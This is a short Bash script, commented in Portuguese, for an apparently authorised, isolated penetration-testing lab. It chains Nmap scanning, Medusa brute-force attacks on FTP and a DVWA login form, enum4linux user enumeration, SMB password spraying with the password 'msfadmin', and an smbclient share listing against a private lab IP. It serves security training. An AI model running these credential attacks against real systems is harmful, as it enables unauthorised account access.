#!/usr/bin/env bash
# Laboratório: brute force com Medusa (ambiente autorizado/isolado)
# Ajuste as variáveis antes de executar.

set -euo pipefail

TARGET="${1:-192.168.15.6}"          # IP da VM alvo (rede isolada/host-only)
USERS_FILE="../wordlists/users.txt"
PASS_FILE="../wordlists/passwords.txt"
SPRAY_PASS="msfadmin"                # Senha única usada no password spraying SMB
LOG_DIR="./logs"

mkdir -p "${LOG_DIR}"

echo "[*] Alvo: ${TARGET}"

# 1) Reconhecimento básico de portas e serviços
echo "[*] Reconhecimento com Nmap (portas 21, 80, 139, 445)"
nmap -sV -p 21,80,139,445 "${TARGET}" -oN "${LOG_DIR}/nmap_scan.txt"

# 2) Brute force FTP (porta 21)
echo "[*] Ataque de força bruta FTP"
medusa -h "${TARGET}" -U "${USERS_FILE}" -P "${PASS_FILE}" -M ftp -t 4 -v 0 \
  -O "${LOG_DIR}/medusa_ftp.log"

# 3) Brute force em formulário web (DVWA - HTTP POST)
# Certifique-se de que o DVWA esteja em Security Level: Low antes do teste.
echo "[*] Ataque em formulário web DVWA"
medusa -h "${TARGET}" -U "${USERS_FILE}" -P "${PASS_FILE}" -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY:"Login failed" -t 4 -v 0 \
  -O "${LOG_DIR}/medusa_dvwa.log"

# 4) Enumeração de usuários e Password Spraying SMB (portas 139/445)
echo "[*] Enumeração de usuários via enum4linux"
enum4linux -U "${TARGET}" | tee "${LOG_DIR}/enum4_output.log" || true

echo "[*] Password spraying SMB (senha única: ${SPRAY_PASS})"
medusa -h "${TARGET}" -U "${USERS_FILE}" -p "${SPRAY_PASS}" -M smbnt -t 4 -v 0 \
  -O "${LOG_DIR}/medusa_smb.log"

# 5) Validação de acesso SMB com credencial encontrada
echo "[*] Validando listagem de compartilhamentos SMB"
smbclient -L "//${TARGET}" -U "${SPRAY_PASS}%${SPRAY_PASS}" || true

echo "[*] Concluído. Logs salvos em ${LOG_DIR}/ e prints em ../images/"